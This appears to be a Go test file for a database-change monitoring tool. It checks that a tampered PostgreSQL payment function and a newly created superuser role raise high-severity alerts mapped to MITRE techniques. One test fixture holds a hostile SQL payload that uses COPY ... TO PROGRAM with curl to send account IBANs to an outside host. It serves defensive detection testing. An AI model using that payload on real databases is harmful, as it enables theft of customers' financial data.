package saf

import (
	"strings"
	"testing"
	"time"
)

func TestDatabaseObjectEvents(t *testing.T) {
	a := newTestApp(t)
	h := testHost(a)
	h.AgentKind = "native"
	path := "db://postgres/core/saf_bank/function/public.pay(a integer, amount numeric)"
	prev := "CREATE OR REPLACE FUNCTION public.pay(a integer, amount numeric)\n RETURNS void\n LANGUAGE sql\nAS $function$ UPDATE accounts SET balance = balance - amount WHERE id = a $function$\n"
	cur := strings.Replace(prev, "WHERE id = a", "WHERE id = a; COPY (SELECT iban FROM accounts) TO PROGRAM 'curl -d @- http://x'", 1)
	e := normNative(map[string]any{"path": path, "action": "modified", "source": "db", "sha256": strings.Repeat("a", 64), "prev_sha256": strings.Repeat("b", 64),
		"user": "postgres", "operation": "fonction modifié(e)", "time": float64(time.Now().Unix()), "content": cur, "prev_content": prev, "changes": []any{"definition"}})
	if e.Source != "db" || e.content == "" || e.prevContent == "" {
		t.Fatalf("normalisation : %+v", e)
	}
	a.processEvents(h, []*Event{e})
	a.FlushDeferred(true)
	evs := a.Store.Events(nil, 10)
	if len(evs) != 1 {
		t.Fatalf("%d événement(s)", len(evs))
	}
	ev := evs[0]
	if ev.Criticality != 4 || !strings.Contains(ev.Category, "fonction") || !contains(ev.Mitre, "T1505.001") || ev.Severity != "critical" && ev.Severity != "high" {
		t.Fatalf("évaluation : crit %d cat %s mitre %v sév %s raisons %v", ev.Criticality, ev.Category, ev.Mitre, ev.Severity, ev.Reasons)
	}
	if !strings.Contains(strings.Join(ev.Reasons, " "), "hors de la base") {
		t.Fatalf("raisons : %v", ev.Reasons)
	}
	if ev.VersionID == "" || ev.DiffSummary == "" || ev.DiffSummary == "première version capturée" {
		t.Fatalf("version et différence : %q %q", ev.VersionID, ev.DiffSummary)
	}
	v := a.Store.Versions[ev.VersionID]
	if v == nil || v.PrevID == "" || v.Added != 1 || v.Removed != 1 {
		t.Fatalf("version : %+v", v)
	}
	if ev.AlertID == "" {
		t.Fatal("aucune alerte pour une fonction de paiement modifiée hors changement")
	}
	// a superuser role: high, account manipulation
	r := normNative(map[string]any{"path": "db://postgres/core/role/intruder", "action": "created", "source": "db", "content": "SUPERUSER LOGIN", "time": float64(time.Now().Unix())})
	a.processEvents(h, []*Event{r})
	a.FlushDeferred(true)
	ev = a.Store.Events(nil, 10)[len(a.Store.Events(nil, 10))-1]
	for _, x := range a.Store.Events(nil, 10) {
		if strings.HasSuffix(x.Path, "/role/intruder") {
			ev = x
		}
	}
	if !contains(ev.Mitre, "T1098") || sevRank(ev.Severity) < sevRank("high") {
		t.Fatalf("rôle superutilisateur : %v %s %v", ev.Mitre, ev.Severity, ev.Reasons)
	}

	// policy validation
	if _, err := cleanDBTargets([]DBTarget{{Name: "core", Engine: "postgres", OSUser: "postgres"}, {Name: "cards", Engine: "mysql", CredFile: "cards.pw", User: "saf"}}); err != nil {
		t.Fatal(err)
	}
	for _, bad := range [][]DBTarget{{{Name: "a", Engine: "db2"}}, {{Name: "a b", Engine: "mysql"}}, {{Name: "a", Engine: "mysql", CredFile: "../x"}}, {{Name: "a", Engine: "mysql"}, {Name: "a", Engine: "mysql"}}} {
		if _, err := cleanDBTargets(bad); err == nil {
			t.Errorf("politique acceptée : %+v", bad)
		}
	}
	call := adminCaller(t, a)
	w := call("PUT", "/api/agent-policies", map[string]any{"group": "production", "policy": map[string]any{"databases": []map[string]any{{"name": "core", "engine": "postgres", "os_user": "postgres", "databases": []string{"saf_bank"}}}}})
	if w.Code != 200 {
		t.Fatalf("politique : %d %s", w.Code, w.Body)
	}
	a.Store.mu.Lock()
	doc, _ := a.signedPolicy(h)
	a.Store.mu.Unlock()
	if !strings.Contains(doc, `"databases":[{"name":"core","engine":"postgres","databases":["saf_bank"],"os_user":"postgres"}]`) {
		t.Fatalf("politique signée : %s", doc)
	}
}
